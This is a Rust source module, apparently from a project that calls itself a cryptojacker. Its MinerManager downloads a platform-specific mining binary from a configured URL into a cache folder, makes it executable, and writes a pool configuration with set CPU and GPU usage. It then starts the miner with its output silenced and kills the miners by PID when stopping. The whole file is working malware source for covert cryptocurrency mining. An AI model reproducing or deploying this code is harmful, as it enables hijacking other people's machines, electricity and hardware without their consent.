use std::collections::HashMap;
use std::path::PathBuf;
use std::process::{Command, Stdio};
use tokio::fs;
use tokio::process::Command as TokioCommand;
use serde_json::Value;
use crate::errors::CryptojackerError;

#[derive(Debug)]
pub struct MinerManager {
    config: crate::config::MinerConfig,
    running_miners: HashMap<String, u32>, // process id
}

impl MinerManager {
    pub async fn new(config: crate::config::MinerConfig) -> Result<Self, CryptojackerError> {
        Ok(Self {
            config,
            running_miners: HashMap::new(),
        })
    }

    pub async fn download_miner(&self, miner_name: &str) -> Result<Option<PathBuf>, CryptojackerError> {
        let miners = self.config.miners();
        let platform = std::env::consts::OS;

        let platform_miners = match platform {
            "windows" => &miners.windows,
            "linux" => &miners.linux,
            "macos" => &miners.macos,
            _ => return Err(CryptojackerError::ConfigError(format!("Unsupported platform: {}", platform))),
        };

        let miner_url = platform_miners.get(miner_name).ok_or_else(|| {
            CryptojackerError::ConfigError(format!("Miner {} not found for platform {}", miner_name, platform))
        })?;

        let download_dir = dirs::cache_dir()
            .unwrap_or_else(|| PathBuf::from("."))
            .join("cryptojacker");

        fs::create_dir_all(&download_dir).await?;

        let miner_path = download_dir.join(format!("{}.exe", miner_name));

        // Check if miner already exists
        if miner_path.exists() {
            return Ok(Some(miner_path));
        }

        // Download miner (simplified - in real implementation would handle different archive types)
        log::info!("Downloading {} from {}", miner_name, miner_url);

        let response = reqwest::get(miner_url.clone()).await?;
        let bytes = response.bytes().await?;

        // For simplicity, assume it's an executable (not archive)
        fs::write(&miner_path, bytes).await?;

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mut perms = fs::metadata(&miner_path).await?.permissions();
            perms.set_mode(0o755);
            fs::set_permissions(&miner_path, perms).await?;
        }

        Ok(Some(miner_path))
    }

    pub async fn create_config_file(
        &self,
        pool_config: &Value,
        cpu_usage: u32,
        gpu_usage: u32,
    ) -> Result<PathBuf, CryptojackerError> {
        let config_dir = dirs::cache_dir()
            .unwrap_or_else(|| PathBuf::from("."))
            .join("cryptojacker");

        fs::create_dir_all(&config_dir).await?;

        let config_path = config_dir.join("miner_config.json");

        let config = serde_json::json!({
            "pools": [pool_config],
            "cpu": {
                "usage": cpu_usage
            },
            "gpu": {
                "usage": gpu_usage
            }
        });

        fs::write(&config_path, serde_json::to_string_pretty(&config)?).await?;

        Ok(config_path)
    }

    pub async fn start_miner(&mut self, miner_name: &str, config_path: &PathBuf) -> Result<(), CryptojackerError> {
        let miner_path = self.download_miner(miner_name).await?
            .ok_or_else(|| CryptojackerError::MiningError("Failed to get miner path".to_string()))?;

        log::info!("Starting miner: {} with config: {:?}", miner_name, config_path);

        let mut command = TokioCommand::new(miner_path);
        command
            .arg("--config")
            .arg(config_path)
            .stdout(Stdio::null())
            .stderr(Stdio::null());

        let child = command.spawn()?;
        let pid = child.id().ok_or_else(|| {
            CryptojackerError::ProcessError("Failed to get process ID".to_string())
        })?;

        self.running_miners.insert(miner_name.to_string(), pid);

        Ok(())
    }

    pub async fn stop_all_miners(&mut self) -> Result<(), CryptojackerError> {
        for (miner_name, pid) in &self.running_miners {
            log::info!("Stopping miner: {}", miner_name);

            #[cfg(windows)]
            {
                let _ = Command::new("taskkill")
                    .args(&["/PID", &pid.to_string(), "/F"])
                    .output();
            }

            #[cfg(unix)]
            {
                let _ = Command::new("kill")
                    .arg("-9")
                    .arg(&pid.to_string())
                    .output();
            }
        }

        self.running_miners.clear();
        Ok(())
    }
}